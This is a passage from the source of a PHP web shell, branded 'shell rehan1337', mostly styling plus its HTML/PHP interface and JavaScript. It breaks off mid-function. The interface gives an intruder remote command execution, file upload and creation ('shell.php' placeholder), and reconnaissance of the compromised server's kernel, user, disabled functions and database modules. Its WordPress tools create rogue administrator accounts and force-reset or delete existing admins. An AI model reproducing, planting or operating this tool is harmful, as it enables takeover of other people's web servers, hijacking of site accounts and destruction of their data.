.tag-purple  { color: #b060ff; border-color: #b060ff; background: rgba(176,96,255,0.08); }
.path-bar {
    background: #0a0a14;
    border: 1px solid #14141f;
    border-left: 3px solid #00f0ff;
    padding: 12px 18px;
    border-radius: 4px;
    margin-bottom: 18px;
    font-size: 13px;
    word-break: break-all;
    box-shadow: 0 0 18px rgba(0, 240, 255, 0.08);
}
.path-bar .label { color: #5a5a7a; margin-right: 10px; letter-spacing: 2px; }
.path-bar a { color: #00f0ff; text-decoration: none; transition: 0.2s; }
.path-bar a:hover { color: #fff; text-shadow: 0 0 10px #00f0ff; }
.path-bar .sep { color: #333; margin: 0 4px; }
.path-bar .home-link {
    color: #00ff9c;
    border: 1px solid rgba(0,255,156,0.4);
    padding: 2px 8px;
    border-radius: 3px;
    margin-left: 8px;
    font-size: 11px;
    letter-spacing: 1px;
}
.path-bar .home-link:hover { background: #00ff9c; color: #000; box-shadow: 0 0 14px #00ff9c; }
.toolbar {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(240px, 1fr));
    gap: 14px;
    margin-bottom: 20px;
}
.tool {
    background: linear-gradient(180deg, #0d0d16 0%, #08080f 100%);
    border: 1px solid #1a1a28;
    border-radius: 6px;
    padding: 14px 16px;
    position: relative;
    transition: 0.3s;
    overflow: hidden;
}
.tool::before {
    content: "";
    position: absolute;
    top: 0; left: 0; right: 0;
    height: 2px;
    background: linear-gradient(90deg, transparent, currentColor, transparent);
    opacity: 0.6;
}
.tool:hover {
    border-color: currentColor;
    box-shadow: 0 0 24px -4px currentColor;
    transform: translateY(-2px);
}
.tool-title {
    font-size: 10px;
    letter-spacing: 3px;
    color: #5a5a7a;
    margin-bottom: 10px;
    display: block;
}
.tool form { display: flex; gap: 8px; flex-wrap: wrap; }
.tool input[type=text], .tool input[type=file] {
    flex: 1 1 120px;
    min-width: 0;
    background: #05050a;
    border: 1px solid #1f1f2e;
    color: #e0e0e8;
    padding: 8px 12px;
    border-radius: 3px;
    font-family: 'Courier New', monospace;
    font-size: 13px;
    outline: none;
    transition: 0.2s;
}
.tool input[type=text]:focus {
    border-color: currentColor;
    box-shadow: 0 0 12px -2px currentColor;
    color: #fff;
}
.tool input[type=file] { color: #7a7a9a; padding: 6px 10px; }
.tool input[type=submit] {
    background: transparent;
    color: currentColor;
    border: 1px solid currentColor;
    padding: 8px 18px;
    font-family: 'Courier New', monospace;
    font-size: 12px;
    letter-spacing: 2px;
    cursor: pointer;
    border-radius: 3px;
    transition: 0.25s;
    flex: 0 0 auto;
}
.tool input[type=submit]:hover {
    background: currentColor;
    color: #000;
    box-shadow: 0 0 20px currentColor;
}
.tool.cmd     { color: #ff3366; }
.tool.upload  { color: #00f0ff; }
.tool.nfile   { color: #00ff9c; }
.tool.ndir    { color: #ffaa00; }
.tool.wpadmin { color: #b060ff; }
.tool.wplist  { color: #00ff9c; }
.toast {
    padding: 14px 20px;
    border-radius: 4px;
    margin-bottom: 16px;
    font-size: 13px;
    letter-spacing: 1px;
}
.toast.success {
    background: rgba(0, 255, 156, 0.08);
    border-left: 3px solid #00ff9c;
    color: #00ff9c;
    box-shadow: 0 0 20px -6px #00ff9c;
}
.toast.error {
    background: rgba(255, 51, 102, 0.08);
    border-left: 3px solid #ff3366;
    color: #ff3366;
    box-shadow: 0 0 20px -6px #ff3366;
}
.term {
    background: #05050a;
    border: 1px solid #1a1a28;
    border-radius: 6px;
    margin-bottom: 18px;
    overflow: hidden;
    box-shadow: 0 0 30px -10px #00f0ff;
}
.term-head {
    background: #0d0d16;
    padding: 10px 16px;
    font-size: 12px;
    color: #7a7a9a;
    border-bottom: 1px solid #1a1a28;
}
.term-head .prompt { color: #00ff9c; }
.term-head .path { color: #00f0ff; }
.term-body {
    padding: 16px;
    margin: 0;
    color: #00ff9c;
    font-size: 13px;
    line-height: 1.6;
    white-space: pre-wrap;
    word-break: break-all;
    max-height: 400px;
    overflow-y: auto;
}
.file-table {
    width: 100%;
    border-collapse: collapse;
    background: #08080f;
    border: 1px solid #14141f;
    border-radius: 6px;
    overflow: hidden;
    font-size: 13px;
}
.file-table thead th {
    background: #0d0d16;
    color: #5a5a7a;
    text-align: left;
    padding: 12px 16px;
    font-size: 10px;
    letter-spacing: 3px;
    border-bottom: 1px solid #1a1a28;
    font-weight: normal;
}
.file-table tbody tr {
    border-bottom: 1px solid #101018;
    transition: 0.15s;
}
.file-table tbody tr:hover {
    background: #0d0d16;
}
.file-table tbody tr.row-dir:hover { background: rgba(0, 240, 255, 0.04); }
.file-table tbody tr.row-file:hover { background: rgba(0, 255, 156, 0.03); }
.file-table td {
    padding: 11px 16px;
    vertical-align: middle;
}
.file-table .mono { font-family: 'Courier New', monospace; color: #7a7a9a; font-size: 12px; }
.file-table .dim  { color: #4a4a5e; }
.fname { text-decoration: none; font-weight: bold; }
.fname.dir {
    animation: rgbDirPulse 2.5s linear infinite;
    text-shadow: 0 0 8px currentColor;
}
.fname.file {
    animation: rgbFilePulse 3s linear infinite;
}
@keyframes rgbDirPulse {
    0%   { color: #00f0ff; text-shadow: 0 0 10px #00f0ff; }
    25%  { color: #00ff9c; text-shadow: 0 0 10px #00ff9c; }
    50%  { color: #ff00aa; text-shadow: 0 0 10px #ff00aa; }
    75%  { color: #ffaa00; text-shadow: 0 0 10px #ffaa00; }
    100% { color: #00f0ff; text-shadow: 0 0 10px #00f0ff; }
}
@keyframes rgbFilePulse {
    0%   { color: #d0d0d8; }
    20%  { color: #ff3366; text-shadow: 0 0 6px #ff3366; }
    40%  { color: #ffee00; text-shadow: 0 0 6px #ffee00; }
    60%  { color: #00ff9c; text-shadow: 0 0 6px #00ff9c; }
    80%  { color: #00f0ff; text-shadow: 0 0 6px #00f0ff; }
    100% { color: #d0d0d8; }
}
.fname.dir:hover { animation: none; color: #fff !important; text-shadow: 0 0 16px #fff; }
.badge {
    display: inline-block;
    font-size: 9px;
    letter-spacing: 1px;
    padding: 3px 7px;
    border-radius: 2px;
    font-weight: bold;
    min-width: 48px;
    text-align: center;
    border: 1px solid;
    animation: badgePulse 2s ease-in-out infinite;
}
@keyframes badgePulse {
    0%, 100% { box-shadow: 0 0 4px currentColor; filter: brightness(1); }
    50%      { box-shadow: 0 0 14px currentColor, 0 0 24px currentColor; filter: brightness(1.5); }
}
.badge-dir  { color: #00f0ff; background: rgba(0,240,255,0.10); border-color: #00f0ff; }
.badge-php  { color: #b060ff; background: rgba(176,96,255,0.10); border-color: #b060ff; }
.badge-html { color: #ff8844; background: rgba(255,136,68,0.10); border-color: #ff8844; }
.badge-js   { color: #ffcc00; background: rgba(255,204,0,0.10); border-color: #ffcc00; }
.badge-css  { color: #4aaaff; background: rgba(74,170,255,0.10); border-color: #4aaaff; }
.badge-txt  { color: #a0a0b4; background: rgba(160,160,180,0.10); border-color: #a0a0b4; }
.badge-log  { color: #a0a0b4; background: rgba(160,160,180,0.10); border-color: #a0a0b4; }
.badge-json { color: #00ff9c; background: rgba(0,255,156,0.10); border-color: #00ff9c; }
.badge-xml  { color: #ff8844; background: rgba(255,136,68,0.10); border-color: #ff8844; }
.badge-md   { color: #a0a0b4; background: rgba(160,160,180,0.10); border-color: #a0a0b4; }
.badge-img  { color: #ff3377; background: rgba(255,51,119,0.10); border-color: #ff3377; }
.badge-zip  { color: #ffaa00; background: rgba(255,170,0,0.10); border-color: #ffaa00; }
.badge-aud  { color: #00ff9c; background: rgba(0,255,156,0.10); border-color: #00ff9c; }
.badge-vid  { color: #b060ff; background: rgba(176,96,255,0.10); border-color: #b060ff; }
.badge-pdf  { color: #ff3366; background: rgba(255,51,102,0.10); border-color: #ff3366; }
.badge-doc  { color: #4aaaff; background: rgba(74,170,255,0.10); border-color: #4aaaff; }
.badge-xls  { color: #00ff9c; background: rgba(0,255,156,0.10); border-color: #00ff9c; }
.badge-csv  { color: #00ff9c; background: rgba(0,255,156,0.10); border-color: #00ff9c; }
.badge-sh   { color: #ffaa00; background: rgba(255,170,0,0.10); border-color: #ffaa00; }
.badge-py   { color: #4aaaff; background: rgba(74,170,255,0.10); border-color: #4aaaff; }
.badge-rb   { color: #ff3366; background: rgba(255,51,102,0.10); border-color: #ff3366; }
.badge-sql  { color: #b060ff; background: rgba(176,96,255,0.10); border-color: #b060ff; }
.badge-cfg  { color: #a0a0b4; background: rgba(160,160,180,0.10); border-color: #a0a0b4; }
.badge-file { color: #7a7a9a; background: rgba(160,160,180,0.08); border-color: #7a7a9a; }
.actions { white-space: nowrap; }
.btn {
    display: inline-block;
    font-size: 10px;
    letter-spacing: 1.5px;
    padding: 5px 10px;
    margin-right: 4px;
    border: 1px solid;
    border-radius: 3px;
    text-decoration: none;
    transition: 0.2s;
    font-weight: bold;
    background: transparent;
    cursor: pointer;
}
.btn-edit   { color: #ffaa00; border-color: rgba(255,170,0,0.5); }
.btn-edit:hover   { background: #ffaa00; color: #000; box-shadow: 0 0 14px #ffaa00; }
.btn-rename { color: #b060ff; border-color: rgba(176,96,255,0.5); }
.btn-rename:hover { background: #b060ff; color: #000; box-shadow: 0 0 14px #b060ff; }
.btn-dl     { color: #4aaaff; border-color: rgba(74,170,255,0.5); }
.btn-dl:hover     { background: #4aaaff; color: #000; box-shadow: 0 0 14px #4aaaff; }
.btn-del    { color: #ff3366; border-color: rgba(255,51,102,0.5); }
.btn-del:hover    { background: #ff3366; color: #000; box-shadow: 0 0 14px #ff3366; }
.btn-rm     { color: #ff3366; border-color: rgba(255,51,102,0.5); }
.btn-rm:hover     { background: #ff3366; color: #000; box-shadow: 0 0 14px #ff3366; }
.btn-reset  { color: #ffaa00; border-color: rgba(255,170,0,0.5); }
.btn-reset:hover  { background: #ffaa00; color: #000; box-shadow: 0 0 14px #ffaa00; }
.btn-disabled {
    color: #3a3a4e;
    border-color: #2a2a3e;
    cursor: not-allowed;
    opacity: 0.6;
}
.footer {
    margin-top: 28px;
    padding-top: 18px;
    border-top: 1px solid #14141f;
    text-align: center;
    font-size: 11px;
    letter-spacing: 3px;
    color: #3a3a4e;
}
.footer .accent { animation: rgbText 3s linear infinite; }
.editor-head {
    background: #12121a;
    padding: 10px 14px;
    border: 1px solid #1f1f2e;
    border-bottom: none;
    display: flex;
    align-items: center;
    gap: 8px;
    border-radius: 6px 6px 0 0;
}
.dot { width: 12px; height: 12px; border-radius: 50%; display: inline-block; }
.dot.red { background: #ff5f56; }
.dot.yellow { background: #ffbd2e; }
.dot.green { background: #27c93f; }
.editor-title { margin-left: 14px; color: #7a7a9a; font-size: 13px; }
.editor-form { margin: 0; }
.editor {
    width: 100%;
    box-sizing: border-box;
    min-height: 65vh;
    background: #0d0d14;
    color: #00ff9c;
    border: 1px solid #1f1f2e;
    border-top: none;
    padding: 18px;
    font-family: 'Courier New', monospace;
    font-size: 14px;
    line-height: 1.6;
    outline: none;
    resize: vertical;
}
.editor:focus { box-shadow: 0 0 0 1px #00f0ff inset; }
.editor-actions { padding: 14px 0; }
.btn-lg {
    padding: 12px 28px;
    font-family: 'Courier New', monospace;
    font-size: 14px;
    letter-spacing: 2px;
    cursor: pointer;
    border-radius: 4px;
    border: 1px solid;
    background: transparent;
    color: #00ff9c;
    border-color: #00ff9c;
    transition: 0.2s;
}
.btn-lg:hover { background: #00ff9c; color: #000; box-shadow: 0 0 20px #00ff9c; }
.rename-form { margin: 0; }
.rename-body {
    background: #0d0d14;
    border: 1px solid #1f1f2e;
    border-top: none;
    padding: 30px;
    display: flex;
    flex-direction: column;
    gap: 12px;
}
.rename-label { color: #5a5a7a; font-size: 11px; letter-spacing: 3px; }
.rename-input {
    background: #05050a;
    border: 1px solid #1f1f2e;
    color: #00ff9c;
    padding: 14px 16px;
    font-family: 'Courier New', monospace;
    font-size: 16px;
    outline: none;
    border-radius: 4px;
    transition: 0.2s;
}
.rename-input:focus { border-color: #00f0ff; box-shadow: 0 0 20px -4px #00f0ff; color: #fff; }
.modal-overlay {
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    background: rgba(0, 0, 0, 0.75);
    backdrop-filter: blur(4px);
    -webkit-backdrop-filter: blur(4px);
    z-index: 1000;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 20px;
    animation: fadeIn 0.25s ease;
}
.modal-overlay.hidden { display: none; }
@keyframes fadeIn {
    from { opacity: 0; }
    to   { opacity: 1; }
}
.modal {
    background: linear-gradient(180deg, #0d0d16 0%, #05050a 100%);
    border: 1px solid #1f1f2e;
    border-top: 2px solid #00ff9c;
    border-radius: 8px;
    max-width: 960px;
    width: 100%;
    max-height: 88vh;
    overflow: hidden;
    display: flex;
    flex-direction: column;
    box-shadow:
        0 0 60px -10px #00ff9c,
        0 0 120px -20px rgba(0, 240, 255, 0.4);
    animation: modalPop 0.3s cubic-bezier(0.34, 1.56, 0.64, 1);
}
@keyframes modalPop {
    from { transform: scale(0.85); opacity: 0; }
    to   { transform: scale(1); opacity: 1; }
}
.modal-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 14px 20px;
    background: #0a0a14;
    border-bottom: 1px solid #1a1a28;
}
.modal-title {
    display: flex;
    align-items: center;
    gap: 10px;
    font-size: 13px;
    letter-spacing: 3px;
    color: #00ff9c;
    text-shadow: 0 0 8px #00ff9c;
}
.modal-title::before {
    content: "▸";
    color: #00f0ff;
    animation: pulseDot 1.2s infinite;
}
.modal-close {
    background: transparent;
    border: 1px solid #ff3366;
    color: #ff3366;
    font-family: 'Courier New', monospace;
    font-size: 12px;
    letter-spacing: 2px;
    padding: 6px 14px;
    border-radius: 3px;
    cursor: pointer;
    transition: 0.2s;
}
.modal-close:hover {
    background: #ff3366;
    color: #000;
    box-shadow: 0 0 16px #ff3366;
}
.modal-body {
    padding: 20px;
    overflow-y: auto;
    flex: 1;
}
.modal-info {
    display: flex;
    gap: 8px;
    flex-wrap: wrap;
    margin-bottom: 16px;
    padding-bottom: 14px;
    border-bottom: 1px solid #14141f;
}
.modal-empty {
    text-align: center;
    padding: 40px 20px;
    color: #7a7a9a;
    font-size: 14px;
    letter-spacing: 1px;
}
.modal-note {
    margin-top: 16px;
    padding: 12px 16px;
    background: rgba(255, 170, 0, 0.06);
    border-left: 3px solid #ffaa00;
    border-radius: 4px;
    font-size: 12px;
    color: #ffaa00;
    line-height: 1.6;
}
.admin-table { margin-top: 8px; }
.submodal-overlay {
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    background: rgba(0, 0, 0, 0.85);
    backdrop-filter: blur(6px);
    -webkit-backdrop-filter: blur(6px);
    z-index: 1100;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 20px;
    animation: fadeIn 0.2s ease;
}
.submodal-overlay.hidden { display: none; }
.submodal {
    background: linear-gradient(180deg, #0d0d16 0%, #05050a 100%);
    border: 1px solid #1f1f2e;
    border-top: 2px solid #ffaa00;
    border-radius: 8px;
    max-width: 520px;
    width: 100%;
    box-shadow:
        0 0 60px -10px #ffaa00,
        0 0 120px -30px rgba(255, 170, 0, 0.4);
    animation: modalPop 0.3s cubic-bezier(0.34, 1.56, 0.64, 1);
}
.submodal-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 14px 20px;
    background: #0a0a14;
    border-bottom: 1px solid #1a1a28;
}
.submodal-title {
    font-size: 12px;
    letter-spacing: 3px;
    color: #ffaa00;
    text-shadow: 0 0 8px #ffaa00;
}
.submodal-body {
    padding: 24px 20px;
    display: flex;
    flex-direction: column;
    gap: 14px;
}
.submodal-target {
    display: flex;
    flex-direction: column;
    gap: 6px;
    padding: 12px 14px;
    background: rgba(0, 240, 255, 0.05);
    border-left: 3px solid #00f0ff;
    border-radius: 4px;
    font-size: 12px;
}
.submodal-target .label {
    color: #5a5a7a;
    letter-spacing: 2px;
    font-size: 10px;
}
.submodal-target .value {
    color: #00f0ff;
    font-weight: bold;
    font-size: 14px;
}
.submodal-label {
    color: #5a5a7a;
    font-size: 11px;
    letter-spacing: 3px;
}
.submodal-input {
    background: #05050a;
    border: 1px solid #1f1f2e;
    color: #00ff9c;
    padding: 14px 16px;
    font-family: 'Courier New', monospace;
    font-size: 15px;
    outline: none;
    border-radius: 4px;
    transition: 0.2s;
    width: 100%;
}
.submodal-input:focus {
    border-color: #ffaa00;
    box-shadow: 0 0 20px -4px #ffaa00;
    color: #fff;
}
.submodal-gen {
    display: flex;
    gap: 8px;
}
.submodal-gen button {
    background: transparent;
    border: 1px solid #00f0ff;
    color: #00f0ff;
    font-family: 'Courier New', monospace;
    font-size: 11px;
    letter-spacing: 2px;
    padding: 8px 14px;
    border-radius: 3px;
    cursor: pointer;
    transition: 0.2s;
}
.submodal-gen button:hover {
    background: #00f0ff;
    color: #000;
    box-shadow: 0 0 16px #00f0ff;
}
.submodal-actions {
    display: flex;
    gap: 10px;
    justify-content: flex-end;
    margin-top: 6px;
}
.submodal-btn {
    font-family: 'Courier New', monospace;
    font-size: 12px;
    letter-spacing: 2px;
    padding: 11px 22px;
    border-radius: 4px;
    border: 1px solid;
    background: transparent;
    cursor: pointer;
    transition: 0.2s;
}
.submodal-btn.cancel {
    color: #7a7a9a;
    border-color: #3a3a4e;
}
.submodal-btn.cancel:hover {
    background: #3a3a4e;
    color: #fff;
}
.submodal-btn.confirm {
    color: #ffaa00;
    border-color: #ffaa00;
}
.submodal-btn.confirm:hover {
    background: #ffaa00;
    color: #000;
    box-shadow: 0 0 20px #ffaa00;
}
.submodal-note {
    padding: 10px 12px;
    background: rgba(255, 51, 102, 0.06);
    border-left: 3px solid #ff3366;
    border-radius: 4px;
    font-size: 11px;
    color: #ff3366;
    line-height: 1.5;
}
::-webkit-scrollbar { width: 10px; height: 10px; }
::-webkit-scrollbar-track { background: #05050a; }
::-webkit-scrollbar-thumb {
    background: linear-gradient(180deg, #00f0ff, #ff0066);
    border-radius: 5px;
}
::-webkit-scrollbar-thumb:hover {
    background: linear-gradient(180deg, #00ff9c, #ff00aa);
}
</style>
</head>
<body>

<canvas id="matrix"></canvas>

<div class="wrap">

    <div class="header">
        <div class="brand">
            <h1 data-text="shell rehan1337">shell rehan1337</h1>
            <span class="ver">V3.7</span>
        </div>
        <div class="status">
            <span class="live">ONLINE</span>
            <span>USER: root</span>
            <span>HOST: <?php echo htmlspecialchars($_SERVER['SERVER_NAME'] ?? 'localhost'); ?></span>
        </div>
    </div>

    <div class="sysinfo">
        <div class="sysinfo-header">
            <span class="sysinfo-title">SYSTEM INFORMATION</span>
            <span class="sysinfo-badge"><?php echo htmlspecialchars(sysinfo_software()); ?></span>
        </div>
        <div class="sysinfo-grid">
            <div class="si-row si-wide">
                <span class="si-label">Uname</span>
                <span class="si-value"><?php echo htmlspecialchars(sysinfo_kernel()); ?></span>
            </div>
            <div class="si-row">
                <span class="si-label">User</span>
                <span class="si-value"><?php echo htmlspecialchars(sysinfo_user()); ?></span>
            </div>
            <div class="si-row">
                <span class="si-label">PHP</span>
                <span class="si-value">
                    <span class="tag tag-cyan"><?php echo htmlspecialchars(phpversion()); ?></span>
                    Safe Mode: <span class="tag <?php echo ini_get('safe_mode') ? 'tag-red' : 'tag-green'; ?>"><?php echo ini_get('safe_mode') ? 'ON' : 'OFF'; ?></span>
                </span>
            </div>
            <div class="si-row">
                <span class="si-label">ServerIP</span>
                <span class="si-value">
                    <span class="tag tag-yellow"><?php echo htmlspecialchars($_SERVER['SERVER_ADDR'] ?? 'N/A'); ?></span>
                    Your IP: <span class="tag tag-magenta"><?php echo htmlspecialchars($_SERVER['REMOTE_ADDR'] ?? 'N/A'); ?></span>
                </span>
            </div>
            <div class="si-row">
                <span class="si-label">DateTime</span>
                <span class="si-value"><?php echo date('Y-m-d H:i:s'); ?></span>
            </div>
            <div class="si-row">
                <span class="si-label">HDD</span>
                <span class="si-value"><?php echo htmlspecialchars(sysinfo_hdd()); ?></span>
            </div>
            <div class="si-row">
                <span class="si-label">Useful</span>
                <span class="si-value mono-dim"><?php echo htmlspecialchars(sysinfo_useful_bins()); ?></span>
            </div>
            <div class="si-row">
                <span class="si-label">Downloader</span>
                <span class="si-value mono-dim"><?php echo htmlspecialchars(sysinfo_downloader()); ?></span>
            </div>
            <div class="si-row si-wide">
                <span class="si-label">Disable Functions</span>
                <span class="si-value"><?php echo htmlspecialchars(sysinfo_disable_functions()); ?></span>
            </div>
            <div class="si-row si-wide">
                <span class="si-label">Modules</span>
                <span class="si-value">
                    CURL: <span class="tag <?php echo sysinfo_check_func('curl_init') ? 'tag-green' : 'tag-red'; ?>"><?php echo sysinfo_bool(sysinfo_check_func('curl_init')); ?></span>
                    | SSH2: <span class="tag <?php echo sysinfo_check_func('ssh2_connect') ? 'tag-green' : 'tag-red'; ?>"><?php echo sysinfo_bool(sysinfo_check_func('ssh2_connect')); ?></span>
                    | MySQL: <span class="tag <?php echo (sysinfo_check_func('mysql_connect') || sysinfo_check_func('mysqli_connect')) ? 'tag-green' : 'tag-red'; ?>"><?php echo sysinfo_bool(sysinfo_check_func('mysql_connect') || sysinfo_check_func('mysqli_connect')); ?></span>
                    | MSSQL: <span class="tag <?php echo sysinfo_check_func('mssql_connect') ? 'tag-green' : 'tag-red'; ?>"><?php echo sysinfo_bool(sysinfo_check_func('mssql_connect')); ?></span>
                    | PgSQL: <span class="tag <?php echo sysinfo_check_func('pg_connect') ? 'tag-green' : 'tag-red'; ?>"><?php echo sysinfo_bool(sysinfo_check_func('pg_connect')); ?></span>
                    | Oracle: <span class="tag <?php echo sysinfo_check_func('oci_connect') ? 'tag-green' : 'tag-red'; ?>"><?php echo sysinfo_bool(sysinfo_check_func('oci_connect')); ?></span>
                    | CGI: <span class="tag <?php echo sysinfo_check_func('putenv') ? 'tag-green' : 'tag-red'; ?>"><?php echo sysinfo_bool(sysinfo_check_func('putenv')); ?></span>
                </span>
            </div>
            <div class="si-row si-wide">
                <span class="si-label">Open_basedir</span>
                <span class="si-value mono-dim"><?php echo htmlspecialchars(sysinfo_openbasedir()); ?></span>
            </div>
            <div class="si-row">
                <span class="si-label">Safe_mode_exec_dir</span>
                <span class="si-value mono-dim"><?php echo htmlspecialchars(sysinfo_safe_mode_dir('safe_mode_exec_dir')); ?></span>
            </div>
            <div class="si-row">
                <span class="si-label">Safe_mode_include_dir</span>
                <span class="si-value mono-dim"><?php echo htmlspecialchars(sysinfo_safe_mode_dir('safe_mode_include_dir')); ?></span>
            </div>
            <div class="si-row si-wide">
                <span class="si-label">PWD</span>
                <span class="si-value"><?php echo htmlspecialchars($base_path); ?> <a class="home-link" href="?<?php echo http_build_query(['path'=>getcwd()]); ?>">Home Shell</a></span>
            </div>
        </div>
    </div>

    <div class="path-bar">
        <span class="label">PATH //</span>
        <?php
        $parts = explode(DIRECTORY_SEPARATOR, $base_path);
        $build = '';
        echo '<a href="?' . http_build_query(['path'=>'/']) . '">root</a>';
        foreach ($parts as $part) {
            if ($part == '') continue;
            $build .= '/' . $part;
            echo ' <span class="sep">/</span> <a href="?' . http_build_query(['path'=>$build]) . '">' . htmlspecialchars($part) . '</a>';
        }
        ?>
    </div>

    <div class="toolbar">

        <div class="tool cmd">
            <span class="tool-title">EXECUTE COMMAND</span>
            <form method="POST">
                <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
                <input type="text" name="cmd" placeholder="id; uname -a" autocomplete="off">
                <input type="submit" value="RUN">
            </form>
        </div>

        <div class="tool upload">
            <span class="tool-title">UPLOAD FILE</span>
            <form method="POST" enctype="multipart/form-data">
                <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
                <input type="file" name="uploaded">
                <input type="submit" value="SEND">
            </form>
        </div>

        <div class="tool nfile">
            <span class="tool-title">CREATE FILE</span>
            <form method="POST">
                <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
                <input type="text" name="newfile" placeholder="shell.php" autocomplete="off">
                <input type="submit" value="NEW">
            </form>
        </div>

        <div class="tool ndir">
            <span class="tool-title">CREATE DIRECTORY</span>
            <form method="POST">
                <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
                <input type="text" name="newdir" placeholder="backup" autocomplete="off">
                <input type="submit" value="MKDIR">
            </form>
        </div>

        <div class="tool wpadmin">
            <span class="tool-title">WP CREATE ADMIN</span>
            <form method="POST">
                <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
                <input type="text" name="wp_user"  placeholder="adminbaru" autocomplete="off">
                <input type="text" name="wp_pass"  placeholder="PasswordKuat123!" autocomplete="off">
                <input type="text" name="wp_email" placeholder="admin@example.com" autocomplete="off">
                <input type="submit" name="wp_create_admin" value="CREATE">
            </form>
        </div>

        <div class="tool wplist">
            <span class="tool-title">WP ADMIN MANAGER</span>
            <form method="POST">
                <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
                <input type="submit" name="wp_list_admins" value="LIST ADMIN" style="width:100%;">
            </form>
        </div>

    </div>

    <?php if ($flash_message): ?>
        <div class="toast success"><?php echo $flash_message; ?></div>
    <?php endif; ?>

    <?php if ($action_output): ?>
        <?php echo $action_output; ?>
    <?php endif; ?>

    <?php echo list_directory($base_path); ?>

    <div class="footer">
        DEEPWORM RESEARCH LAB <span class="accent">//</span> shell rehan1337 <span class="accent">//</span> zero-gate
    </div>

</div>

<div class="modal-overlay <?php echo $auto_open_modal ? '' : 'hidden'; ?>" id="adminModal">
    <div class="modal">
        <div class="modal-head">
            <span class="modal-title">WORDPRESS ADMIN MANAGER</span>
            <button type="button" class="modal-close" onclick="closeAdminModal()">CLOSE ✕</button>
        </div>
        <div class="modal-body">
            <?php echo $modal_html; ?>
        </div>
    </div>
</div>

<div class="submodal-overlay hidden" id="resetModal">
    <div class="submodal">
        <div class="submodal-head">
            <span class="submodal-title">⚠ RESET ADMIN PASSWORD</span>
            <button type="button" class="modal-close" onclick="closeResetModal()">✕</button>
        </div>
        <form method="POST" id="resetForm" class="submodal-body">
            <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
            <input type="hidden" name="wp_reset_admin" value="1">
            <input type="hidden" name="reset_id"   id="reset_id_input" value="">
            <input type="hidden" name="reset_user" id="reset_user_input" value="">

            <div class="submodal-target">
                <span class="label">TARGET USER</span>
                <span class="value" id="reset_target_display">—</span>
            </div>

            <label class="submodal-label">PASSWORD BARU</label>
            <input type="text" name="reset_pass" id="reset_pass_input" class="submodal-input" placeholder="Min. 6 karakter" autocomplete="off">

            <div class="submodal-gen">
                <button type="button" onclick="generatePassword()">⚡ GENERATE STRONG</button>
                <button type="button" onclick="showPassword()">👁 SHOW</button>
            </div>

            <div class="submodal-note">
                ⚠️ Password akan diganti secara paksa. User akan otomatis logout jika sedang login. Pastikan kamu mencatat password barunya!
            </div>

            <div class="submodal-actions">
                <button type="button" class="submodal-btn cancel" onclick="closeResetModal()">CANCEL</button>
                <button type="submit" class="submodal-btn confirm">RESET PASSWORD</button>
            </div>
        </form>
    </div>
</div>

<form method="POST" id="deleteAdminForm" style="display:none;">
    <input type="hidden" name="path" value="<?php echo htmlspecialchars($base_path); ?>">
    <input type="hidden" name="del_id" id="del_id_input" value="">
    <input type="hidden" name="del_user" id="del_user_input" value="">
    <input type="hidden" name="wp_delete_admin" value="1">
</form>

<script>
(function() {
    const canvas = document.getElementById('matrix');
    if (!canvas) return;
    const ctx = canvas.getContext('2d');
    let w, h, cols, drops;

    function resize() {
        w = canvas.width = window.innerWidth;
        h = canvas.height = window.innerHeight;
        cols = Math.floor(w / 14);
        drops = new Array(cols).fill(1);
    }
    resize();
    window.addEventListener('resize', resize);

    const chars = 'アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン0123456789ABCDEF'.split('');

    function draw() {
        ctx.fillStyle = 'rgba(5, 5, 10, 0.08)';
        ctx.fillRect(0, 0, w, h);
        ctx.font = '14px monospace';
        for (let i = 0; i < drops.length; i++) {
            const text = chars[Math.floor(Math.random() * chars.length)];
            const x = i * 14;
            const y = drops[i] * 14;
            const hue = (i * 12 + Date.now() / 40) % 360;
            ctx.fillStyle = 'hsl(' + hue + ', 100%, 60%)';
            ctx.fillText(text, x, y);
            if (y > h && Math.random() > 0.975) drops[i] = 0;
            drops[i]++;
        }
    }
    setInterval(draw, 45);
})();

document.querySelectorAll('.fname.dir, .btn').forEach(el => {
    el.addEventListener('mouseenter', () => {
        el.style.transform = 'translateX(' + (Math.random() * 3 - 1.5) + 'px)';
        setTimeout(() => el.style.transform = '', 120);
    });
});

function closeAdminModal() {
    const m = document.getElementById('adminModal');
    if (m) m.classList.add('hidden');
}

document.addEventListener('DOMContentLoaded', () => {
    const m = document.getElementById('adminModal');
    if (m) {
        m.addEventListener('click', (e) => {
            if (e.target === m) closeAdminModal();
        });
    }
    const rm = document.getElementById('resetModal');
    if (rm) {
        rm.addEventListener('click', (e) => {
            if (e.target === rm) closeResetModal();
        });
    }
    document.addEventListener('keydown', (e) => {
        if (e.key === 'Escape') {
            closeResetModal();
            closeAdminModal();
        }
    });
});

function doDeleteAdmin(id, username) {
    if (!confirm('⚠️  HAPUS ADMIN?\n\nID       : ' + id + '\nUsername : ' + username + '\n\nUser ini akan dihapus permanen dari WordPress. Lanjutkan?')) {
        return false;
    }
    document.getElementById('del_id_input').value   = id;
    document.getElementById('del_user_input').value = username;
    document.getElementById('deleteAdminForm').submit();
    return false;
}

function openResetAdmin(id, username) {
    document.getElementById('reset_id_input').value     = id;
    document.getElementById('reset_user_input').value   = username;
    document.getElementById('reset_target_display').textContent = '#' + id + ' — ' + username;
    document.getElementById('reset_pass_input').value   = '';
    document.getElementById('resetModal').classList.remove('hidden');
    setTimeout(() => document.getElementById('reset_pass_input').focus(), 100);
    return false;
}

function closeResetModal() {
    const m = document.getElementById('resetModal');
    if (m) m.classList.add('hidden');
}

function generatePassword() {
